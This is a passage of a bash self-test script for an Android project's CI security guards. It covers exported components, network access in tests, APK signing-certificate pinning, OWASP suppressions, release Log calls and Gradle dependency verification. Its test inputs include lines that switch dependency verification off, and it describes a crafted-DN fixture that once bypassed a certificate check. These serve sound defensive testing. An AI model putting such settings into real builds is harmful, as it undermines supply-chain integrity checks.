LUMIO_RELEASE_COMPONENTS='<activity android:name="app.lumio.MainActivity" android:exported="true"/><receiver android:name="androidx.profileinstaller.ProfileInstallReceiver" android:exported="true" android:permission="android.permission.DUMP"/>' \
    manifest_tree none "$off" "$off" "$off"
expect_pass "the allow-listed components in the :lumio release manifest" "$manifest_guard"
APP_DEBUG_COMPONENTS='<activity android:name="app.lensly.UnlistedActivity" android:exported="true"/>' \
    APP_RELEASE_COMPONENTS='<activity android:name="app.lensly.UnlistedActivity" android:exported="true"/>' manifest_tree none "$off" "$off" "$off"
expect_error_naming "an exported activity not on the allow-list in the :app release manifest" app.lensly.UnlistedActivity "$manifest_guard"
LUMIO_DEBUG_COMPONENTS='<activity android:name="app.lumio.UnlistedActivity" android:exported="true"/>' \
    LUMIO_RELEASE_COMPONENTS='<activity android:name="app.lumio.UnlistedActivity" android:exported="true"/>' manifest_tree none "$off" "$off" "$off"
expect_error_naming "an exported activity not on the allow-list in the :lumio release manifest" app.lumio.UnlistedActivity "$manifest_guard"
APP_RELEASE_COMPONENTS='<activity android:name="app.lumio.MainActivity" android:exported="true"/>' manifest_tree none "$off" "$off" "$off"
expect_error_naming "a component allow-listed only for :lumio in the :app release manifest" app.lumio.MainActivity "$manifest_guard"
manifest_tree none "$off" "$off" "$off"
rm "$work/mf/scripts/ci/exported-components.txt"
expect_fail "a missing exported components allow-list" "$manifest_guard"
manifest_tree none "$off" "$off" "$off"
printf 'app app.lensly.UnlistedActivity\n' >>"$work/mf/scripts/ci/exported-components.txt"
expect_fail "an exported components allow-list entry without a reason" "$manifest_guard"
manifest_tree none "$off" "$off" "$off"

# --- check-test-network.sh: a network reference in a chain testFixtures source set is found (#4197).
net_tree() {
    # net_tree <path>: a tree holding a copy of the guard and one Kotlin file with a network reference at <path>.
    rm -rf "$work/net"
    mkdir -p "$work/net/scripts/ci" "$work/net/$(dirname "$1")"
    cp "$root/scripts/ci/check-test-network.sh" "$work/net/scripts/ci/"
    printf 'val u = java.net.URL("https://example.com/x")\n' >"$work/net/$1"
}
net_tree chains/evm/signer/src/testFixtures/kotlin/p/Probe.kt
bash "$work/net/scripts/ci/check-test-network.sh" >/dev/null 2>&1 && fail "a network reference in a chain testFixtures source set was accepted"
net_tree chains/evm/signer/src/test/kotlin/p/Probe.kt
bash "$work/net/scripts/ci/check-test-network.sh" >/dev/null 2>&1 && fail "a network reference in a chain test source set was accepted"
# Every test source set of the repository is scanned (#4255, including app/src/testDebug and lumio/src/testDebug): a network reference
# planted in each one is found, so a source set that the guard does not list fails here.
while IFS= read -r set; do
    net_tree "$set/Probe.kt"
    if bash "$work/net/scripts/ci/check-test-network.sh" >/dev/null 2>&1; then fail "a network reference in $set was accepted"; fi
done < <(find . -type d -path '*/src/*' -not -path '*/build/*' | sed 's|^\./||' | awk -F/ '$(NF-1) == "src" && ($NF ~ /^test/ || $NF ~ /^androidTest/)')

# --- check-compose-test-rule.sh: the v1 rule in a unit-test source set fails; v2, androidTest and design/ pass (#4346).
compose_tree() {
    # compose_tree <path> <import>: a tree holding a copy of the guard and one Kotlin file with <import> at <path>.
    rm -rf "$work/compose"
    mkdir -p "$work/compose/scripts/ci" "$work/compose/$(dirname "$1")"
    cp "$root/scripts/ci/check-compose-test-rule.sh" "$work/compose/scripts/ci/"
    printf 'import %s\n' "$2" >"$work/compose/$1"
}
compose_guard=$work/compose/scripts/ci/check-compose-test-rule.sh
junit4=androidx.compose.ui.test.junit4
for name in createComposeRule createAndroidComposeRule createEmptyComposeRule '*'; do
    compose_tree lumio/src/test/java/p/ProbeTest.kt "$junit4.$name"
    expect_fail "a unit test that imports the v1 $name" bash "$compose_guard"
done
for set in vault-gate/src/test chains/evm/signer/src/testFixtures app/src/testDebug app/src/test/java/p/build; do
    compose_tree "$set/ProbeTest.kt" "$junit4.createComposeRule"
    expect_fail "the v1 rule in $set" bash "$compose_guard"
done
compose_tree lumio/src/test/java/p/ProbeTest.kt "$junit4.v2.createComposeRule"
expect_pass "a unit test on the v2 rule" bash "$compose_guard"
compose_tree lumio/src/test/java/p/ProbeTest.kt "$junit4.ComposeContentTestRule"
expect_pass "a unit test that imports a junit4 rule type" bash "$compose_guard"
compose_tree app/src/androidTest/java/p/ProbeTest.kt "$junit4.createComposeRule"
expect_pass "the v1 rule in an instrumented test" bash "$compose_guard"
compose_tree design/approved/p/tools/src/test/ProbeTest.kt "$junit4.createComposeRule"
expect_pass "the v1 rule under design/" bash "$compose_guard"

# --- release.yml "Verify the signature and the permissions" (#4176, #4244, GHSA-4f29-vvrj-jc8w): the step's run text runs unchanged,
# with stub build tools, in a tree that holds the real Lumio allow-list and check-release-cert.sh. A Lumio APK may request only the
# allow-listed permissions; a Lensly APK may not request INTERNET. The single DER certificate hash must equal the app's pinned
# digest. The verify fixtures are real build-tools 37.0.0 apksigner outputs for the published Lensly/Lumio APKs, a throwaway key, a
# rotated APK with two keys, a two-signer APK and a rotated APK whose crafted DN injects the pinned digest line, plus synthetic
# v3.2-scheme, two-signer-count and extra-PEM-block outputs, stored gzip-compressed so the secret scan does not flag their public
# key digest lines and decoded here into the temp work tree.
verify_step=$work/verify-step.sh
cert_step='.jobs.publish.steps[] | select(.name == "Verify the signature and the permissions")'
yq -r "$cert_step | .run" "$root/.github/workflows/release.yml" >"$verify_step"
cert_lensly=$(yq -r "$cert_step | .env.EXPECTED_CERT_SHA256_LENSLY" "$root/.github/workflows/release.yml")
cert_lumio=$(yq -r "$cert_step | .env.EXPECTED_CERT_SHA256_LUMIO" "$root/.github/workflows/release.yml")
mkdir -p "$work/release-certs"
for compressed in "$root"/scripts/ci/fixtures/release-certs/*.verify.txt.gz; do
    gzip -dc "$compressed" >"$work/release-certs/$(basename "$compressed" .gz)"
done
fixtures=$work/release-certs
tools=$work/build-tools
mkdir -p "$tools"
cat >"$tools/zipalign" <<'STUB'
#!/usr/bin/env bash
exit 0
STUB
cat >"$tools/apksigner" <<'STUB'
#!/usr/bin/env bash
cat "$APKSIGNER_VERIFY"
STUB
cat >"$tools/aapt2" <<'STUB'
#!/usr/bin/env bash
cat "$PERMISSIONS_DUMP"
STUB
chmod +x "$tools/zipalign" "$tools/apksigner" "$tools/aapt2"
# verify_apk <app> <aapt2 permissions dump> [<verify fixture, default the app's published release> <lensly pin> <lumio pin>]: runs
# the step on one APK. Prints its output; its status is the step's.
verify_apk() {
    local app=$1 tree=$work/verify fixture=${3:-} lensly_pin=${4-$cert_lensly} lumio_pin=${5-$cert_lumio}
    if [ -z "$fixture" ]; then
        case "$app" in
            lensly) fixture=$fixtures/lensly-v2.0.1.verify.txt ;;
            lumio) fixture=$fixtures/lumio-v2.1.0.verify.txt ;;
            *) fail "verify_apk has no fixture for app $app"; return 1 ;;
        esac
    fi
    rm -rf "$tree"
    mkdir -p "$tree/dist" "$tree/scripts/ci"
    cp "$root/scripts/ci/lumio-permissions.txt" "$root/scripts/ci/check-release-cert.sh" "$tree/scripts/ci/"
    : >"$tree/dist/$app.apk"
    printf '%s\n' "$2" >"$work/permissions-dump.txt"
    : >"$work/github-env"
    (cd "$tree" && APP=$app APK=$app.apk BUILD_TOOLS=$tools PERMISSIONS_DUMP=$work/permissions-dump.txt APKSIGNER_VERIFY="$fixture" \
        EXPECTED_CERT_SHA256_LENSLY="$lensly_pin" EXPECTED_CERT_SHA256_LUMIO="$lumio_pin" GITHUB_ENV=$work/github-env bash "$verify_step" 2>&1)
}
# permission_dump <permission...>: the lines that aapt2 dump permissions prints for these uses-permission entries.
permission_dump() {
    local permission
    for permission in "$@"; do
        printf "uses-permission: name='%s'\n" "$permission"
    done
}
if ! output=$(verify_apk lumio "$(permission_dump android.permission.INTERNET android.permission.CAMERA)"); then
    fail "a Lumio APK that requests only allow-listed permissions was rejected: $output"
fi
output=$(verify_apk lumio "$(permission_dump android.permission.INTERNET android.permission.READ_CONTACTS)") \
    && fail "a Lumio APK that requests android.permission.READ_CONTACTS was accepted"
grep -q 'android.permission.READ_CONTACTS' <<<"$output" || fail "the Lumio rejection does not name android.permission.READ_CONTACTS: $output"
output=$(verify_apk lensly "$(permission_dump android.permission.INTERNET)") \
    && fail "a Lensly APK that requests android.permission.INTERNET was accepted"
grep -q 'must not request android.permission.INTERNET' <<<"$output" || fail "the Lensly rejection does not name android.permission.INTERNET: $output"
# The pinned signing-certificate digest (GHSA-4f29-vvrj-jc8w): the published certificates pass and record CERT_SHA256.
verify_apk lensly "" >/dev/null || fail "a Lensly APK with the pinned certificate was rejected"
grep -qx "CERT_SHA256=$cert_lensly" "$work/github-env" || fail "the verify step did not record the Lensly CERT_SHA256 in GITHUB_ENV"
verify_apk lumio "" >/dev/null || fail "a Lumio APK with the pinned certificate was rejected"
grep -qx "CERT_SHA256=$cert_lumio" "$work/github-env" || fail "the verify step did not record the Lumio CERT_SHA256 in GITHUB_ENV"
# Another single certificate, a rotated APK, a rotated header and a multiple-signer APK fail. In particular the crafted DN in
# injected-dn.verify.txt injects the pinned Lensly digest line that the old text parser accepted; the DER hash still rejects it.
output=$(verify_apk lensly "" "$fixtures/other.verify.txt") && fail "a Lensly APK signed with another certificate was accepted"
grep -q 'not the pinned lensly signing certificate' <<<"$output" || fail "the Lensly certificate mismatch does not name the pinned certificate: $output"
output=$(verify_apk lumio "" "$fixtures/other.verify.txt") && fail "a Lumio APK signed with another certificate (build-tools 37 format) was accepted"
grep -q 'not the pinned lumio signing certificate' <<<"$output" || fail "the Lumio certificate mismatch does not name the pinned certificate: $output"
output=$(verify_apk lensly "" "$fixtures/rotated.verify.txt") && fail "a v3.1 rotated APK was accepted"
grep -q 'v3.1 key rotation' <<<"$output" || fail "the rotated-APK rejection does not name v3.1 key rotation: $output"
output=$(verify_apk lensly "" "$fixtures/multi-signer.verify.txt") && fail "a multiple-signer APK was accepted"
grep -q 'not signed with the v3 scheme' <<<"$output" || fail "the real two-signer APK rejection does not name the missing v3 scheme: $output"
output=$(verify_apk lensly "" "$fixtures/injected-dn.verify.txt") \
    && fail "a rotated APK whose crafted DN injects the pinned Lensly digest line was accepted"
grep -q 'v3.1 key rotation' <<<"$output" || fail "the injected-DN APK rejection does not name v3.1 key rotation: $output"
output=$(verify_apk lensly "" "$fixtures/v3.2.verify.txt") && fail "a v3.2 rotation or hybrid APK was accepted"
grep -q 'v3.2 key rotation or hybrid signing' <<<"$output" || fail "the v3.2 APK rejection does not name v3.2: $output"
output=$(verify_apk lensly "" "$fixtures/multi-signer-count.verify.txt") \
    && fail "an APK reporting two signers with v2, v3 and one PEM block was accepted"
grep -q 'no single signer' <<<"$output" || fail "the two-signer count rejection does not name the signer-count check: $output"
output=$(verify_apk lensly "" "$fixtures/extra-cert-block.verify.txt") \
    && fail "an APK with two PEM certificate blocks and one signer count was accepted"
grep -q 'not one' <<<"$output" || fail "the extra-certificate-block rejection does not name the block-count check: $output"
[ -s "$work/github-env" ] && fail "a rejected APK wrote to GITHUB_ENV: $(cat "$work/github-env")"
sed 's/^Verified using v3\.1 scheme .*: false$/Verified using v3.1 scheme (APK Signature Scheme v3.1): true/' \
    "$fixtures/lensly-v2.0.1.verify.txt" >"$work/rotated-pinned.verify.txt"
output=$(verify_apk lensly "" "$work/rotated-pinned.verify.txt") && fail "a v3.1 rotation header with the pinned certificate was accepted"
grep -q 'v3.1 key rotation' <<<"$output" || fail "a rotation header with the pinned certificate is not named: $output"
# Negative digest cases are near misses so a prefix, suffix or substring comparison would be caught.
last_diff="${cert_lensly%?}3"
first_diff="f${cert_lensly:1}"
truncated="${cert_lensly:0:63}"
mid_diff="${cert_lensly:0:32}0${cert_lensly:33}"
longer="${cert_lensly}0"
[ "$last_diff" != "$cert_lensly" ] && [ "$first_diff" != "$cert_lensly" ] && [ "$mid_diff" != "$cert_lensly" ] \
    || fail "the near-miss digest fixtures equal the Lensly pin"
for spec in "last-character:$last_diff" "first-character:$first_diff" "63-characters:$truncated" "middle-character:$mid_diff" "longer:$longer"; do
    output=$(verify_apk lensly "" "" "${spec#*:}" "$cert_lumio") \
        && fail "a Lensly pin differing in $spec was accepted"
    ! grep -q 'not the pinned lensly signing certificate' <<<"$output" \
        && fail "the near-miss pin ($spec) was rejected for another reason: $output"
done
lumio_last="${cert_lumio%?}6"
[ "$lumio_last" != "$cert_lumio" ] || fail "the near-miss Lumio pin equals the Lumio pin"
output=$(verify_apk lumio "" "" "$cert_lensly" "$lumio_last") \
    && fail "a Lumio pin differing in its last hex character was accepted"
output=$(verify_apk lensly "" "" "" "$cert_lumio") \
    && fail "an empty Lensly certificate pin was accepted"
grep -q 'EXPECTED_CERT_SHA256_LENSLY is empty' <<<"$output" || fail "an empty certificate pin is not named: $output"
sed '/^-----END CERTIFICATE-----$/d' "$fixtures/lensly-v2.0.1.verify.txt" >"$work/no-end.verify.txt"
output=$(verify_apk lensly "" "$work/no-end.verify.txt") && fail "a certificate block without its end marker was accepted"
grep -q 'not one' <<<"$output" || fail "a missing end marker is not named: $output"

# --- check-owasp-suppressions.sh: each packageUrl pin of app/owasp-suppressions.xml matches a resolved dependency (#4279, #4278).
owasp=$root/scripts/ci/check-owasp-suppressions.sh
expect_pass "the real OWASP suppression pins" "$owasp" "$root"
owasp_tree=$work/owasp
rm -rf "$owasp_tree"
mkdir -p "$owasp_tree/app" "$owasp_tree/gradle" "$owasp_tree/lumio"
cp "$root/lumio/owasp-suppressions.xml" "$owasp_tree/lumio/owasp-suppressions.xml"
cp "$root/gradle/libs.versions.toml" "$root/gradle/verification-metadata.xml" "$owasp_tree/gradle/"
# The pin of the #4278 incident: CVE-2012-2055 pinned to zxing-cpp 3.1.1 while the catalog resolves 3.2.2.
perl -pe 's/android\@3\\\.2\\\.2\$/android\@3\\.1\\.1\$/' "$root/app/owasp-suppressions.xml" >"$owasp_tree/app/owasp-suppressions.xml"
cmp -s "$root/app/owasp-suppressions.xml" "$owasp_tree/app/owasp-suppressions.xml" && fail "the stale-pin fixture changed nothing"
expect_error_naming "a pin at a version the catalog no longer resolves" app/owasp-suppressions.xml "$owasp" "$owasp_tree"
printf '<suppressions>\n' >"$owasp_tree/app/owasp-suppressions.xml"
expect_error_naming "a suppression file that cannot be parsed" app/owasp-suppressions.xml "$owasp" "$owasp_tree"
printf '<suppressions/>\n' >"$owasp_tree/app/owasp-suppressions.xml"
expect_error_naming "a suppression file with no packageUrl" app/owasp-suppressions.xml "$owasp" "$owasp_tree"

# The Lumio pin of GHSA-p22c-cv6w-qc6x is checked too: a pin at an OkHttp version the catalog no longer resolves is rejected.
cp "$root/app/owasp-suppressions.xml" "$owasp_tree/app/owasp-suppressions.xml"
expect_pass "the real Lumio suppression pin" "$owasp" "$root"
perl -pe 's/okhttp\@5\\\.5\\\.1\$/okhttp\@5\\.4\\.0\$/' "$root/lumio/owasp-suppressions.xml" >"$owasp_tree/lumio/owasp-suppressions.xml"
cmp -s "$root/lumio/owasp-suppressions.xml" "$owasp_tree/lumio/owasp-suppressions.xml" && fail "the stale Lumio pin fixture changed nothing"
expect_error_naming "a Lumio pin at an OkHttp version the catalog no longer resolves" lumio/owasp-suppressions.xml "$owasp" "$owasp_tree"

# --- check-release-dex-log.sh (#4318, #4319): each APK is a ZIP whose classes*.dex hold the text dexdump would print, and the stub dexdump
# prints it back, so the cases need no Android SDK.
dexlog=$root/scripts/ci/check-release-dex-log.sh
dl=$work/dex-log
mkdir -p "$dl/sdk/build-tools/9.0.0" "$dl/sdk/build-tools/36.0.0"
printf '#!/usr/bin/env bash\n[ "$1" = -d ] || exit 2\ncat "$2"\n' >"$dl/dexdump"
printf '#!/usr/bin/env bash\nexit 1\n' >"$dl/dexdump-broken"
cp "$dl/dexdump" "$dl/sdk/build-tools/36.0.0/dexdump"
cp "$dl/dexdump-broken" "$dl/sdk/build-tools/9.0.0/dexdump"
chmod +x "$dl/dexdump" "$dl/dexdump-broken" "$dl/sdk/build-tools/36.0.0/dexdump" "$dl/sdk/build-tools/9.0.0/dexdump"
# dex_dump <instruction...>: the dump of one class with one method that holds the instructions.
dex_dump() {
    printf "  Class descriptor  : 'La/b;'\n000110:                                        |[000110] a.b.c:()V\n"
    local instruction
    for instruction in "$@"; do
        printf '000124: 7120 0100 1000                         |0000: %s // method@0001\n' "$instruction"
    done
}
# dex_apk <apk> <entry> <text> [<entry> <text>...]: a ZIP with these entries.
dex_apk() {
    python3 -I -c 'import os, sys, zipfile
with zipfile.ZipFile(sys.argv[1], "w") as z:
    for name, text in zip(sys.argv[2::2], sys.argv[3::2]):
        z.writestr(name, os.fsencode(text))' "$@"
}
log_call() { printf 'invoke-static {v0, v1}, Landroid/util/Log;.%s:(Ljava/lang/String;Ljava/lang/String;)I' "$1"; }
dexlog_with() { env DEXDUMP="$dl/dexdump" "$dexlog" "$@"; }
# A read-only Log method, a logger of another class and a string that names Log.d write nothing to android.util.Log.
dex_apk "$dl/clean.apk" classes.dex "$(dex_dump \
    'invoke-static {v0, v1}, Landroid/util/Log;.isLoggable:(Ljava/lang/String;I)Z' \
    'invoke-static {v0}, Landroid/util/Log;.getStackTraceString:(Ljava/lang/Throwable;)Ljava/lang/String;' \
    'invoke-static {v0, v1}, La/Log;.d:(Ljava/lang/String;Ljava/lang/String;)I' \
    'const-string v0, "Landroid/util/Log;.d:("')"
expect_pass "a release APK with no Log write call" dexlog_with "$dl/clean.apk"
expect_pass "dexdump of the newest build-tools under ANDROID_HOME" env -u DEXDUMP ANDROID_HOME="$dl/sdk" "$dexlog" "$dl/clean.apk"
for method in v d i w e wtf println; do
    dex_apk "$dl/call.apk" classes.dex "$(dex_dump "$(log_call "$method")")"
    expect_error_naming "a Log.$method call" "$dl/call.apk" dexlog_with "$dl/call.apk"
    grep -q "a.b.c calls Log.$method\$" <<<"$(dexlog_with "$dl/call.apk" 2>&1)" || fail "the Log.$method call is not named by class and method"
done
dex_apk "$dl/call.apk" classes.dex "$(dex_dump 'invoke-static/range {v0 .. v2}, Landroid/util/Log;.w:(Ljava/lang/String;Ljava/lang/String;Ljava/lang/Throwable;)I')"
expect_error_naming "a Log call in the range form" "$dl/call.apk" dexlog_with "$dl/call.apk"
# A DEX string need not be UTF-8 (a modified UTF-8 NUL, a lone surrogate), and dexdump prints its bytes as they are.
dex_apk "$dl/bytes.apk" classes.dex "$(dex_dump $'const-string v0, "\xc0\x80\xed\xa0\x80"' "$(log_call d)")"
expect_error_naming "a Log call after a string that is not UTF-8" "$dl/bytes.apk" env LC_ALL=en_US.UTF-8 DEXDUMP="$dl/dexdump" "$dexlog" "$dl/bytes.apk"
dex_apk "$dl/second.apk" classes.dex "$(dex_dump return-void)" classes2.dex "$(dex_dump "$(log_call d)")"
expect_error_naming "a Log call in classes2.dex" "$dl/second.apk" dexlog_with "$dl/second.apk"
expect_error_naming "a Log call in the second APK" "$dl/second.apk" dexlog_with "$dl/clean.apk" "$dl/second.apk"
expect_fail "no APK argument" dexlog_with
expect_error_naming "an APK that does not exist" "$dl/none.apk" dexlog_with "$dl/none.apk"
printf 'not a zip\n' >"$dl/text.apk"
expect_error_naming "an APK that is not a ZIP" "$dl/text.apk" dexlog_with "$dl/text.apk"
dex_apk "$dl/nodex.apk" assets/classes.dex "$(dex_dump return-void)"
expect_error_naming "an APK with no classes*.dex" "$dl/nodex.apk" dexlog_with "$dl/nodex.apk"
dex_apk "$dl/noclass.apk" classes.dex "Processing 'classes.dex'..."
expect_error_naming "a DEX of which dexdump dumps no class" "$dl/noclass.apk" dexlog_with "$dl/noclass.apk"
expect_error_naming "a dexdump that fails" "$dl/clean.apk" env DEXDUMP="$dl/dexdump-broken" "$dexlog" "$dl/clean.apk"
expect_fail "a DEXDUMP that does not exist" env DEXDUMP="$dl/no-dexdump" "$dexlog" "$dl/clean.apk"
expect_fail "no DEXDUMP and no ANDROID_HOME" env -u DEXDUMP -u ANDROID_HOME "$dexlog" "$dl/clean.apk"

# --- check-dependency-verification.sh: each case is one tracked file in its own repository (#4397). The flag, property and API names
# are written in pieces, so neither the guard nor a search for them reads this script as a file that switches verification off.
dv_tree=$work/dv
dv_guard=$dv_tree/scripts/ci/check-dependency-verification.sh
dv_case() {
    # dv_case <path> <line>: the guard and one tracked file that holds the line.
    rm -rf "$dv_tree"
    mkdir -p "$dv_tree/scripts/ci" "$dv_tree/$(dirname "$1")"
    cp "$root/scripts/ci/check-dependency-verification.sh" "$dv_guard"
    printf '%s\n' "$2" >"$dv_tree/$1"
    git -C "$dv_tree" init -q
    git -C "$dv_tree" add -A
}
dv=dependency-verification dv_short=-F dv_key=org.gradle.dependency".verification" dv_workflow=.github/workflows/x.yml
for value in off lenient OFF; do
    dv_case gradle.properties "$dv_key=$value"
    expect_fail "the verification property set to $value" "$dv_guard"
    dv_case "$dv_workflow" "      run: ./gradlew --$dv $value assemble"
    expect_fail "the verification flag set to $value in a workflow" "$dv_guard"
    dv_case "$dv_workflow" "      run: ./gradlew --$dv=$value assemble"
    expect_fail "the verification flag set to $value with =" "$dv_guard"
done
dv_case gradle.properties "systemProp.$dv_key : lenient"
expect_fail "the verification system property" "$dv_guard"
dv_case scripts/ci/x.sh "./gradlew $dv_short off assemble"
expect_fail "the short form of the verification flag" "$dv_guard"
dv_case scripts/ci/x.sh "GRADLE_OPTS='-D$dv_key=off' ./gradlew assemble"
expect_fail "the verification property in GRADLE_OPTS" "$dv_guard"
dv_case app/build.gradle.kts "configurations.all { resolutionStrategy.disableDependency""Verification() }"
expect_fail "a build file that disables verification" "$dv_guard"
dv_case scripts/ci/x.sh "grep $dv_short \"official\" notes.txt"
expect_pass "a longer word that starts with off" "$dv_guard"
dv_case "$dv_workflow" "      run: ./gradlew --$dv strict -f off.gradle assemble"
expect_pass "a strict verification flag and a lower-case -f" "$dv_guard"
dv_case docs/a.md "--$dv off"
expect_pass "a document that names the flag" "$dv_guard"
expect_pass "the tracked files of the repository" "$root/scripts/ci/check-dependency-verification.sh"

if [ "$failed" -ne 0 ]; then
    exit 1
fi
echo "selftest-guards: ok"
